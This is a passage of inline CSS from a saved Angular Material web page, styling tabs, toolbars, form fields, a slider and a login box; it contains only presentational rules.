    .mat-step-header[_ngcontent-ieb-c9] .mat-step-icon-state-edit[_ngcontent-ieb-c9] {
      background-color: #009688;
      color: #fff
    }

    .mat-step-header[_ngcontent-ieb-c9] .mat-step-icon-state-error[_ngcontent-ieb-c9] {
      background-color: transparent;
      color: #f44336
    }

    .mat-step-header[_ngcontent-ieb-c9] .mat-step-label.mat-step-label-active[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .87)
    }

    .mat-step-header[_ngcontent-ieb-c9] .mat-step-label.mat-step-label-error[_ngcontent-ieb-c9] {
      color: #f44336
    }

    .mat-stepper-horizontal[_ngcontent-ieb-c9],
    .mat-stepper-vertical[_ngcontent-ieb-c9] {
      background-color: #fff
    }

    .mat-stepper-vertical-line[_ngcontent-ieb-c9]::before {
      border-left-color: rgba(0, 0, 0, .12)
    }

    .mat-horizontal-stepper-header[_ngcontent-ieb-c9]::after,
    .mat-horizontal-stepper-header[_ngcontent-ieb-c9]::before,
    .mat-stepper-horizontal-line[_ngcontent-ieb-c9] {
      border-top-color: rgba(0, 0, 0, .12)
    }

    .mat-sort-header-arrow[_ngcontent-ieb-c9] {
      color: #757575
    }

    .mat-tab-header[_ngcontent-ieb-c9],
    .mat-tab-nav-bar[_ngcontent-ieb-c9] {
      border-bottom: 1px solid rgba(0, 0, 0, .12)
    }

    .mat-tab-group-inverted-header[_ngcontent-ieb-c9] .mat-tab-header[_ngcontent-ieb-c9],
    .mat-tab-group-inverted-header[_ngcontent-ieb-c9] .mat-tab-nav-bar[_ngcontent-ieb-c9] {
      border-top: 1px solid rgba(0, 0, 0, .12);
      border-bottom: none
    }

    .mat-tab-label[_ngcontent-ieb-c9],
    .mat-tab-link[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .87)
    }

    .mat-tab-label.mat-tab-disabled[_ngcontent-ieb-c9],
    .mat-tab-link.mat-tab-disabled[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .38)
    }

    .mat-tab-header-pagination-chevron[_ngcontent-ieb-c9] {
      border-color: rgba(0, 0, 0, .87)
    }

    .mat-tab-header-pagination-disabled[_ngcontent-ieb-c9] .mat-tab-header-pagination-chevron[_ngcontent-ieb-c9] {
      border-color: rgba(0, 0, 0, .38)
    }

    .mat-tab-group[class*=mat-background-][_ngcontent-ieb-c9] .mat-tab-header[_ngcontent-ieb-c9],
    .mat-tab-nav-bar[class*=mat-background-][_ngcontent-ieb-c9] {
      border-bottom: none;
      border-top: none
    }

    .mat-tab-group.mat-primary[_ngcontent-ieb-c9] .mat-tab-label.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-primary[_ngcontent-ieb-c9] .mat-tab-label.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-primary[_ngcontent-ieb-c9] .mat-tab-link.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-primary[_ngcontent-ieb-c9] .mat-tab-link.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-primary[_ngcontent-ieb-c9] .mat-tab-label.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-primary[_ngcontent-ieb-c9] .mat-tab-label.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-primary[_ngcontent-ieb-c9] .mat-tab-link.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-primary[_ngcontent-ieb-c9] .mat-tab-link.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled) {
      background-color: rgba(178, 223, 219, .3)
    }

    .mat-tab-group.mat-primary[_ngcontent-ieb-c9] .mat-ink-bar[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-primary[_ngcontent-ieb-c9] .mat-ink-bar[_ngcontent-ieb-c9] {
      background-color: #009688
    }

    .mat-tab-group.mat-primary.mat-background-primary[_ngcontent-ieb-c9] .mat-ink-bar[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-primary.mat-background-primary[_ngcontent-ieb-c9] .mat-ink-bar[_ngcontent-ieb-c9] {
      background-color: #fff
    }

    .mat-tab-group.mat-accent[_ngcontent-ieb-c9] .mat-tab-label.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-accent[_ngcontent-ieb-c9] .mat-tab-label.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-accent[_ngcontent-ieb-c9] .mat-tab-link.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-accent[_ngcontent-ieb-c9] .mat-tab-link.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-accent[_ngcontent-ieb-c9] .mat-tab-label.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-accent[_ngcontent-ieb-c9] .mat-tab-label.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-accent[_ngcontent-ieb-c9] .mat-tab-link.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-accent[_ngcontent-ieb-c9] .mat-tab-link.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled) {
      background-color: rgba(187, 222, 251, .3)
    }

    .mat-tab-group.mat-accent[_ngcontent-ieb-c9] .mat-ink-bar[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-accent[_ngcontent-ieb-c9] .mat-ink-bar[_ngcontent-ieb-c9] {
      background-color: #2196f3
    }

    .mat-tab-group.mat-accent.mat-background-accent[_ngcontent-ieb-c9] .mat-ink-bar[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-accent.mat-background-accent[_ngcontent-ieb-c9] .mat-ink-bar[_ngcontent-ieb-c9] {
      background-color: #fff
    }

    .mat-tab-group.mat-warn[_ngcontent-ieb-c9] .mat-tab-label.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-warn[_ngcontent-ieb-c9] .mat-tab-label.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-warn[_ngcontent-ieb-c9] .mat-tab-link.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-warn[_ngcontent-ieb-c9] .mat-tab-link.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-warn[_ngcontent-ieb-c9] .mat-tab-label.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-warn[_ngcontent-ieb-c9] .mat-tab-label.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-warn[_ngcontent-ieb-c9] .mat-tab-link.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-warn[_ngcontent-ieb-c9] .mat-tab-link.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled) {
      background-color: rgba(255, 205, 210, .3)
    }

    .mat-tab-group.mat-warn[_ngcontent-ieb-c9] .mat-ink-bar[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-warn[_ngcontent-ieb-c9] .mat-ink-bar[_ngcontent-ieb-c9] {
      background-color: #f44336
    }

    .mat-tab-group.mat-warn.mat-background-warn[_ngcontent-ieb-c9] .mat-ink-bar[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-warn.mat-background-warn[_ngcontent-ieb-c9] .mat-ink-bar[_ngcontent-ieb-c9] {
      background-color: #fff
    }

    .mat-tab-group.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-label.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-label.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-link.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-link.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-label.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-label.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-link.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-link.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled) {
      background-color: rgba(178, 223, 219, .3)
    }

    .mat-tab-group.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-header[_ngcontent-ieb-c9],
    .mat-tab-group.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-links[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-header[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-links[_ngcontent-ieb-c9] {
      background-color: #009688
    }

    .mat-tab-group.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-label[_ngcontent-ieb-c9],
    .mat-tab-group.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-link[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-label[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-link[_ngcontent-ieb-c9] {
      color: #fff
    }

    .mat-tab-group.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-label.mat-tab-disabled[_ngcontent-ieb-c9],
    .mat-tab-group.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-link.mat-tab-disabled[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-label.mat-tab-disabled[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-link.mat-tab-disabled[_ngcontent-ieb-c9] {
      color: rgba(255, 255, 255, .4)
    }

    .mat-tab-group.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-header-pagination-chevron[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-header-pagination-chevron[_ngcontent-ieb-c9] {
      border-color: #fff
    }

    .mat-tab-group.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-header-pagination-disabled[_ngcontent-ieb-c9] .mat-tab-header-pagination-chevron[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-primary[_ngcontent-ieb-c9] .mat-tab-header-pagination-disabled[_ngcontent-ieb-c9] .mat-tab-header-pagination-chevron[_ngcontent-ieb-c9] {
      border-color: rgba(255, 255, 255, .4)
    }

    .mat-tab-group.mat-background-primary[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-primary[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9] {
      background-color: rgba(255, 255, 255, .12)
    }

    .mat-tab-group.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-label.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-label.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-link.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-link.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-label.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-label.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-link.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-link.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled) {
      background-color: rgba(187, 222, 251, .3)
    }

    .mat-tab-group.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-header[_ngcontent-ieb-c9],
    .mat-tab-group.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-links[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-header[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-links[_ngcontent-ieb-c9] {
      background-color: #2196f3
    }

    .mat-tab-group.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-label[_ngcontent-ieb-c9],
    .mat-tab-group.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-link[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-label[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-link[_ngcontent-ieb-c9] {
      color: #fff
    }

    .mat-tab-group.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-label.mat-tab-disabled[_ngcontent-ieb-c9],
    .mat-tab-group.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-link.mat-tab-disabled[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-label.mat-tab-disabled[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-link.mat-tab-disabled[_ngcontent-ieb-c9] {
      color: rgba(255, 255, 255, .4)
    }

    .mat-tab-group.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-header-pagination-chevron[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-header-pagination-chevron[_ngcontent-ieb-c9] {
      border-color: #fff
    }

    .mat-tab-group.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-header-pagination-disabled[_ngcontent-ieb-c9] .mat-tab-header-pagination-chevron[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-accent[_ngcontent-ieb-c9] .mat-tab-header-pagination-disabled[_ngcontent-ieb-c9] .mat-tab-header-pagination-chevron[_ngcontent-ieb-c9] {
      border-color: rgba(255, 255, 255, .4)
    }

    .mat-tab-group.mat-background-accent[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-accent[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9] {
      background-color: rgba(255, 255, 255, .12)
    }

    .mat-tab-group.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-label.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-label.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-link.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-link.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-label.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-label.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-link.cdk-keyboard-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-link.cdk-program-focused[_ngcontent-ieb-c9]:not(.mat-tab-disabled) {
      background-color: rgba(255, 205, 210, .3)
    }

    .mat-tab-group.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-header[_ngcontent-ieb-c9],
    .mat-tab-group.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-links[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-header[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-links[_ngcontent-ieb-c9] {
      background-color: #f44336
    }

    .mat-tab-group.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-label[_ngcontent-ieb-c9],
    .mat-tab-group.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-link[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-label[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-link[_ngcontent-ieb-c9] {
      color: #fff
    }

    .mat-tab-group.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-label.mat-tab-disabled[_ngcontent-ieb-c9],
    .mat-tab-group.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-link.mat-tab-disabled[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-label.mat-tab-disabled[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-link.mat-tab-disabled[_ngcontent-ieb-c9] {
      color: rgba(255, 255, 255, .4)
    }

    .mat-tab-group.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-header-pagination-chevron[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-header-pagination-chevron[_ngcontent-ieb-c9] {
      border-color: #fff
    }

    .mat-tab-group.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-header-pagination-disabled[_ngcontent-ieb-c9] .mat-tab-header-pagination-chevron[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-warn[_ngcontent-ieb-c9] .mat-tab-header-pagination-disabled[_ngcontent-ieb-c9] .mat-tab-header-pagination-chevron[_ngcontent-ieb-c9] {
      border-color: rgba(255, 255, 255, .4)
    }

    .mat-tab-group.mat-background-warn[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9],
    .mat-tab-nav-bar.mat-background-warn[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9] {
      background-color: rgba(255, 255, 255, .12)
    }

    .mat-toolbar[_ngcontent-ieb-c9] {
      background: #f5f5f5;
      color: rgba(0, 0, 0, .87)
    }

    .mat-toolbar.mat-primary[_ngcontent-ieb-c9] {
      background: #009688;
      color: #fff
    }

    .mat-toolbar.mat-accent[_ngcontent-ieb-c9] {
      background: #2196f3;
      color: #fff
    }

    .mat-toolbar.mat-warn[_ngcontent-ieb-c9] {
      background: #f44336;
      color: #fff
    }

    .mat-toolbar[_ngcontent-ieb-c9] .mat-focused[_ngcontent-ieb-c9] .mat-form-field-ripple[_ngcontent-ieb-c9],
    .mat-toolbar[_ngcontent-ieb-c9] .mat-form-field-ripple[_ngcontent-ieb-c9],
    .mat-toolbar[_ngcontent-ieb-c9] .mat-form-field-underline[_ngcontent-ieb-c9] {
      background-color: currentColor
    }

    .mat-toolbar[_ngcontent-ieb-c9] .mat-focused[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9],
    .mat-toolbar[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9],
    .mat-toolbar[_ngcontent-ieb-c9] .mat-form-field.mat-focused[_ngcontent-ieb-c9] .mat-select-arrow[_ngcontent-ieb-c9],
    .mat-toolbar[_ngcontent-ieb-c9] .mat-select-arrow[_ngcontent-ieb-c9],
    .mat-toolbar[_ngcontent-ieb-c9] .mat-select-value[_ngcontent-ieb-c9] {
      color: inherit
    }

    .mat-toolbar[_ngcontent-ieb-c9] .mat-input-element[_ngcontent-ieb-c9] {
      caret-color: currentColor
    }

    .mat-tooltip[_ngcontent-ieb-c9] {
      background: rgba(97, 97, 97, .9)
    }

    .mat-tree[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif;
      background: #fff
    }

    .mat-nested-tree-node[_ngcontent-ieb-c9],
    .mat-tree-node[_ngcontent-ieb-c9] {
      font-weight: 400;
      font-size: 14px;
      color: rgba(0, 0, 0, .87)
    }

    .mat-snack-bar-container[_ngcontent-ieb-c9] {
      color: rgba(255, 255, 255, .7);
      background: #323232;
      box-shadow: 0 3px 5px -1px rgba(0, 0, 0, .2), 0 6px 10px 0 rgba(0, 0, 0, .14), 0 1px 18px 0 rgba(0, 0, 0, .12)
    }

    .mat-simple-snackbar-action[_ngcontent-ieb-c9] {
      color: #2196f3
    }

    .mat-form-field[_ngcontent-ieb-c9] {
      font-size: inherit;
      font-weight: 400;
      line-height: 1.125;
      font-family: Roboto, "Helvetica Neue", sans-serif
    }

    [_nghost-ieb-c9] {
      display: block;
      background: url(/content/blue_pattern.png) center center/cover fixed;
      margin-right: 10%
    }

    .login[_ngcontent-ieb-c9] {
      background: #fff;
      width: 380px;
      height: 700px
    }

    .login[_ngcontent-ieb-c9] .login-header[_ngcontent-ieb-c9] {
      background: #ffff;
      color: #ffff;
      padding: 24px
    }

    .login[_ngcontent-ieb-c9] .login-header[_ngcontent-ieb-c9] .logo[_ngcontent-ieb-c9] {
      height: 25px;
      width: auto
    }

    .login[_ngcontent-ieb-c9] .login-content[_ngcontent-ieb-c9] {
      padding: 24px 42px 42px
    }

    .login[_ngcontent-ieb-c9] .login-content[_ngcontent-ieb-c9] .mat-form-field[_ngcontent-ieb-c9] {
      width: 100%
    }

    .login[_ngcontent-ieb-c9] .login-content[_ngcontent-ieb-c9] .extra-options[_ngcontent-ieb-c9] {
      margin: 16px 0 32px
    }

    .login[_ngcontent-ieb-c9] .login-content[_ngcontent-ieb-c9] .extra-options[_ngcontent-ieb-c9] .remember-me[_ngcontent-ieb-c9] {
      color: #777
    }

    .login[_ngcontent-ieb-c9] .login-content[_ngcontent-ieb-c9] a[_ngcontent-ieb-c9] {
      text-decoration: none;
      color: #2196f3
    }

    .login[_ngcontent-ieb-c9] .login-content[_ngcontent-ieb-c9] a[_ngcontent-ieb-c9]:hover {
      text-decoration: underline
    }

    .login[_ngcontent-ieb-c9] .login-content[_ngcontent-ieb-c9] .notice[_ngcontent-ieb-c9] {
      color: red;
      text-align: center
    }

    .login[_ngcontent-ieb-c9] .login-content[_ngcontent-ieb-c9] .note[_ngcontent-ieb-c9] {
      color: #777;
      margin: 24px 0 0;
      text-align: center
    }

    .login[_ngcontent-ieb-c9] .login-content[_ngcontent-ieb-c9] .center-text[_ngcontent-ieb-c9] {
      text-align: center
    }

    .sliderImg[_ngcontent-ieb-c9] {
      display: flex;
      justify-content: center;
      align-items: center;
      -webkit-transform: scale(.9);
      transform: scale(.9);
      transition: all .15s ease-in-out
    }

    .sliderButtons[_ngcontent-ieb-c9] {
      flex-direction: row;
      align-self: center;
      text-align: center
    }

    .sliderButtons[_ngcontent-ieb-c9]:focus,
    .sliderButtons[_ngcontent-ieb-c9]:hover {
      opacity: 1
    }

    .previousBtn[_ngcontent-ieb-c9] {
      margin-right: 15px
    }

    .mat-icon-size[_ngcontent-ieb-c9] {
      font-size: 30px;
      height: 30px;
      width: 30px;
      color: #56af31;
      cursor: pointer
    }
  </style>
<style type="text/css">
    /*
  @angular/flex-layout - workaround for possible browser quirk with mediaQuery listeners
  see http://bit.ly/2sd4HMP
*/
    @media screen and (min-width: 600px),
    screen and (min-width: 960px),
    screen and (min-width: 1280px),
    screen and (min-width: 1920px),
    screen and (min-width: 1920px) and (max-width: 4999.99px),
    screen and (max-width: 1919.99px),
    screen and (min-width: 1280px) and (max-width: 1919.99px),
    screen and (max-width: 1279.99px),
    screen and (min-width: 960px) and (max-width: 1279.99px),
    screen and (max-width: 959.99px),
    screen and (min-width: 600px) and (max-width: 959.99px),
    screen and (max-width: 599.99px),
    screen and (min-width: 0px) and (max-width: 599.99px),
    print {
      .fx-query-test {}
    }
  </style>
  <style>
    .mat-form-field {
      display: inline-block;
      position: relative;
      text-align: left
    }

    [dir=rtl] .mat-form-field {
      text-align: right
    }

    .mat-form-field-wrapper {
      position: relative
    }

    .mat-form-field-flex {
      display: inline-flex;
      align-items: baseline;
      box-sizing: border-box;
      width: 100%
    }

    .mat-form-field-prefix,
    .mat-form-field-suffix {
      white-space: nowrap;
      flex: none;
      position: relative
    }

    .mat-form-field-infix {
      display: block;
      position: relative;
      flex: auto;
      min-width: 0;
      width: 180px
    }

    @media (-ms-high-contrast:active) {
      .mat-form-field-infix {
        border-image: linear-gradient(transparent, transparent)
      }
    }

    .mat-form-field-label-wrapper {
      position: absolute;
      left: 0;
      box-sizing: content-box;
      width: 100%;
      height: 100%;
      overflow: hidden;
      pointer-events: none
    }

    [dir=rtl] .mat-form-field-label-wrapper {
      left: auto;
      right: 0
    }

    .mat-form-field-label {
      position: absolute;
      left: 0;
      font: inherit;
      pointer-events: none;
      width: 100%;
      white-space: nowrap;
      text-overflow: ellipsis;
      overflow: hidden;
      transform-origin: 0 0;
      transition: transform .4s cubic-bezier(.25, .8, .25, 1), color .4s cubic-bezier(.25, .8, .25, 1), width .4s cubic-bezier(.25, .8, .25, 1);
      display: none
    }

    [dir=rtl] .mat-form-field-label {
      transform-origin: 100% 0;
      left: auto;
      right: 0
    }

    .mat-form-field-can-float.mat-form-field-should-float .mat-form-field-label,
    .mat-form-field-empty.mat-form-field-label {
      display: block
    }

    .mat-form-field-autofill-control:-webkit-autofill+.mat-form-field-label-wrapper .mat-form-field-label {
      display: none
    }

    .mat-form-field-can-float .mat-form-field-autofill-control:-webkit-autofill+.mat-form-field-label-wrapper .mat-form-field-label {
      display: block;
      transition: none
    }

    .mat-input-server:focus+.mat-form-field-label-wrapper .mat-form-field-label,
    .mat-input-server[placeholder]:not(:placeholder-shown)+.mat-form-field-label-wrapper .mat-form-field-label {
      display: none
    }

    .mat-form-field-can-float .mat-input-server:focus+.mat-form-field-label-wrapper .mat-form-field-label,
    .mat-form-field-can-float .mat-input-server[placeholder]:not(:placeholder-shown)+.mat-form-field-label-wrapper .mat-form-field-label {
      display: block
    }

    .mat-form-field-label:not(.mat-form-field-empty) {
      transition: none
    }

    .mat-form-field-underline {
      position: absolute;
      width: 100%;
      pointer-events: none;
      transform: scaleY(1.0001)
    }

    .mat-form-field-ripple {
      position: absolute;
      left: 0;
      width: 100%;
      transform-origin: 50%;
      transform: scaleX(.5);
      opacity: 0;
      transition: background-color .3s cubic-bezier(.55, 0, .55, .2)
    }

    .mat-form-field.mat-focused .mat-form-field-ripple,
    .mat-form-field.mat-form-field-invalid .mat-form-field-ripple {
      opacity: 1;
      transform: scaleX(1);
      transition: transform .3s cubic-bezier(.25, .8, .25, 1), opacity .1s cubic-bezier(.25, .8, .25, 1), background-color .3s cubic-bezier(.25, .8, .25, 1)
    }

    .mat-form-field-subscript-wrapper {
      position: absolute;
      box-sizing: border-box;
      width: 100%;
      overflow: hidden
    }

    .mat-form-field-label-wrapper .mat-icon,
    .mat-form-field-subscript-wrapper .mat-icon {
      width: 1em;
      height: 1em;
      font-size: inherit;
      vertical-align: baseline
    }

    .mat-form-field-hint-wrapper {
      display: flex
    }

    .mat-form-field-hint-spacer {
      flex: 1 0 1em
    }

    .mat-error {
      display: block
    }

    .mat-form-field-control-wrapper {
      position: relative
    }

    .mat-form-field._mat-animation-noopable .mat-form-field-label,
    .mat-form-field._mat-animation-noopable .mat-form-field-ripple {
      transition: none
    }
  </style>
  <style>
    .mat-form-field-appearance-fill .mat-form-field-flex {
      border-radius: 4px 4px 0 0;
      padding: .75em .75em 0 .75em
    }

    @media (-ms-high-contrast:active) {
      .mat-form-field-appearance-fill .mat-form-field-flex {
        outline: solid 1px
      }
    }

    .mat-form-field-appearance-fill .mat-form-field-underline::before {
      content: '';
      display: block;
      position: absolute;
      bottom: 0;
      height: 1px;
      width: 100%
    }

    .mat-form-field-appearance-fill .mat-form-field-ripple {
      bottom: 0;
      height: 2px
    }

    @media (-ms-high-contrast:active) {
      .mat-form-field-appearance-fill .mat-form-field-ripple {
        height: 0;
        border-top: solid 2px
      }
    }

    .mat-form-field-appearance-fill:not(.mat-form-field-disabled) .mat-form-field-flex:hover~.mat-form-field-underline .mat-form-field-ripple {
